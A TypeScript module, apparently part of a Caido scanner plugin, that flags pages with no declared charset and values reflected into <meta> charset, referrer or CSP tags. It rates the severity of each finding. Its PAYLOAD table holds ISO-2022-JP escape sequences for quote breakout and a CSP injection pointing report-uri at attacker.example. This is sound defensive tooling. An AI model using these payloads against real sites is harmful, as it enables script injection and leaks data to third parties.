import type { CaidoRequest, CaidoResponse, ProbeSpec } from "#core/caido";
import type { GadgetType, SeverityTier } from "#core/types";
import { matchTags } from "#utils/text";

// A page with no declared charset (docs/reflection-gap-plan.md, Q13) and values reflected in
// a <meta> tag (Q22).

const BYTE_ORDER_MARK = "\ufeff";
const CONTENT_TYPE_EQUIV = "content-type";
const CSP_EQUIV = "content-security-policy";
const DIRECTIVE_SEPARATOR = ";";
const GET = "GET";
const HEAD = "HEAD";
const HTML_MIME = "text/html";
const POST = "POST";
const REFERRER_NAME = "referrer";

// ISO-2022-JP escapes: ESC ( J makes "\" a yen sign (a backslash escape stops escaping);
// ESC $ B switches to two-byte JIS X 0208 and swallows the next char (a closing quote).
export const CHARSET_ESCAPES = ["\u001b$B", "\u001b(J"];

const CHARSET = {
  quoted: "Charset Sniffing (ISO-2022-JP, quoted)",
  other: "Charset Sniffing (ISO-2022-JP)",
  none: "No Charset Declared",
};

export const CHARSET_LABEL =
  /^charset sniffing \(iso-2022-jp(?:, quoted)?\)$|^no charset declared$/;

function contentTypeOf(message: CaidoResponse | ProbeSpec): string {
  return message.getHeader("Content-Type")?.[0] ?? "";
}

// An HTML response that declares no charset in its Content-Type, a <meta> or a BOM: the
// browser guesses one, and escape sequences in reflected text can make it pick ISO-2022-JP.
export function lacksCharset(response: CaidoResponse, body: string): boolean {
  const contentType = contentTypeOf(response).toLowerCase();
  if (!contentType.startsWith(HTML_MIME)) {
    return false;
  }
  if (/charset\s*=/.test(contentType) || body.startsWith(BYTE_ORDER_MARK)) {
    return false;
  }
  return !/<meta\b[^>]*charset\s*=/i.test(body);
}

// Request body types an HTML form can send: a cross-site page can make a victim's browser
// load the response of such a POST as a page.
const FORM_BODY_TYPES = new Set([
  "application/x-www-form-urlencoded",
  "multipart/form-data",
  "text/plain",
]);

// Whether a victim's browser can load the response as a page, where it guesses a missing
// charset: a GET, or a POST with a body a form can send. fetch and XHR read a page with no
// charset as UTF-8 (checked in Chromium), so a JSON POST, a PUT or a DELETE never decodes as
// ISO-2022-JP.
export function loadableAsPage(request: CaidoRequest | ProbeSpec): boolean {
  const spec = "toSpec" in request ? request.toSpec() : request;
  const method = spec.getMethod().toUpperCase();
  if (isSafeMethod(method)) {
    return true;
  }
  if (method !== POST) {
    return false;
  }
  return isFormBodyType(contentTypeOf(spec));
}

function isSafeMethod(method: string): boolean {
  return method === GET || method === HEAD;
}

function isFormBodyType(contentType: string): boolean {
  const [mime = ""] = contentType.split(";");
  const base = mime.trim().toLowerCase();
  return !base || FORM_BODY_TYPES.has(base);
}

// `hasRawEscape`: whether either escape came back raw. A quoted attribute or JS string is where a
// swallowed quote or a dead backslash breaks out.
export function charsetLabel(hasRawEscape: boolean, context: string): string {
  if (!hasRawEscape) {
    return CHARSET.none;
  }
  return /\((["'])\)/.test(context) ? CHARSET.quoted : CHARSET.other;
}

export function charsetSeverity(label: string): SeverityTier {
  if (label === CHARSET.quoted) {
    return "high";
  }
  if (label === CHARSET.other) {
    return "medium";
  }
  return "low";
}

const META = {
  charset: "Meta Charset Control",
  charsetBody: "Meta Charset Control (body reflection)",
  referrer: "Meta Referrer Policy",
  csp: "Meta CSP",
  cspReport: "Meta CSP (report-uri)",
};

export const META_LABEL =
  /^meta (?:charset control(?: \(body reflection\))?|referrer policy|csp(?: \(report-uri\))?)$/;

export type MetaKind = "charset" | "referrer" | "csp";

function attr(tag: string, name: string): string | undefined {
  const match = new RegExp(`\\b${name}\\s*=\\s*(?:"([^"]*)"|'([^']*)'|([^\\s>]*))`, "i").exec(tag);
  return match ? (match[1] ?? match[2] ?? match[3] ?? "") : undefined;
}

const META_TAG = /<meta\b[^>]*>/iy;

function declaresCharset(tag: string, value: string, equiv: string | undefined): boolean {
  if (attr(tag, "charset")?.includes(value)) {
    return true;
  }
  return equiv === CONTENT_TYPE_EQUIV && /charset\s*=/i.test(attr(tag, "content") ?? "");
}

function cspMeta(content: string, value: string): { kind: MetaKind; reportUri: boolean } {
  const directive = content.split(";").find((part) => part.includes(value)) ?? "";
  return { kind: "csp", reportUri: /^\s*report-(?:uri|to)\b/i.test(directive) };
}

function metaKindOf(
  tag: string,
  value: string,
): { kind: MetaKind; reportUri: boolean } | undefined {
  const equiv = attr(tag, "http-equiv")?.toLowerCase();
  if (declaresCharset(tag, value, equiv)) {
    return { kind: "charset", reportUri: false };
  }
  if (attr(tag, "name")?.toLowerCase() === REFERRER_NAME) {
    return { kind: "referrer", reportUri: false };
  }
  if (equiv === CSP_EQUIV) {
    return cspMeta(attr(tag, "content") ?? "", value);
  }
  return undefined;
}

// The meta tag a reflection of `value` sits in, and for a CSP whether it lands in report-uri.
export function metaTagAt(
  body: string,
  value: string,
  matches: Array<[number, number]>,
): { kind: MetaKind; reportUri: boolean } | undefined {
  for (const match of matchTags(body, "meta", META_TAG)) {
    const start = match.index ?? 0;
    const end = start + match[0].length;
    if (!matches.some(([matchStart]) => matchStart >= start && matchStart < end)) {
      continue;
    }
    const found = metaKindOf(match[0], value);
    if (found) {
      return found;
    }
  }
  return undefined;
}

// `chars` are the breakout chars that arrived: ";" lets a CSP value add its own report-uri.
export function metaLabel(found: { kind: MetaKind; reportUri: boolean }, chars: string[]): string {
  if (found.kind === "charset") {
    return META.charset;
  }
  if (found.kind === "referrer") {
    return META.referrer;
  }
  return found.reportUri || chars.includes(DIRECTIVE_SEPARATOR) ? META.cspReport : META.csp;
}

// A meta charset is high once something else in the body can be re-read in the new charset.
export function metaWithBody(label: string, hasOtherReflection: boolean): string {
  return label === META.charset && hasOtherReflection ? META.charsetBody : label;
}

export function metaSeverity(label: string): SeverityTier {
  if (label === META.charsetBody) {
    return "high";
  }
  if (label === META.cspReport) {
    return "medium";
  }
  return "low";
}

export function charsetMetaGadget(label: string): GadgetType | undefined {
  if (label === CHARSET.none) {
    return "no-charset";
  }
  if (label === META.charset) {
    return "charset-control";
  }
  if (label === META.referrer) {
    return "referrer-policy";
  }
  if (label === META.csp) {
    return "meta-csp";
  }
  return undefined;
}

const ASSESSMENT: Record<string, string> = {
  [CHARSET.quoted]:
    "No charset is declared and ISO-2022-JP escapes reflect raw: a browser that " +
    "detects ISO-2022-JP lets `ESC $ B` swallow the closing quote or `ESC ( J` turn `\\` into `¥`",
  [CHARSET.other]:
    "No charset is declared and ISO-2022-JP escapes reflect raw: a browser can be " +
    "made to decode the page as ISO-2022-JP",
  [CHARSET.none]:
    "No charset is declared: a reflection that keeps an escape sequence would let " +
    "a browser pick ISO-2022-JP",
  [META.charset]: "The value sets the page's charset in a <meta> tag",
  [META.charsetBody]:
    "The value sets the page's charset in a <meta> tag, and other reflected text " +
    "can be re-read in it (UTF-7, ISO-2022-JP)",
  [META.referrer]: "The value sets the page's referrer policy: `unsafe-url` leaks full URLs",
  [META.csp]: "The value sits in a <meta> Content-Security-Policy",
  [META.cspReport]: "The value can set a <meta> Content-Security-Policy report URI",
};

export function charsetMetaAssessment(label: string): string | undefined {
  return ASSESSMENT[label];
}

const PAYLOAD: Record<string, string> = {
  [CHARSET.quoted]: "%1B$B",
  [CHARSET.other]: "%1B(J",
  [META.charsetBody]: "UTF-7",
  [META.referrer]: "unsafe-url",
  [META.cspReport]: "; report-uri https://attacker.example/",
};

export function charsetMetaPayload(label: string): string | undefined {
  return PAYLOAD[label];
}
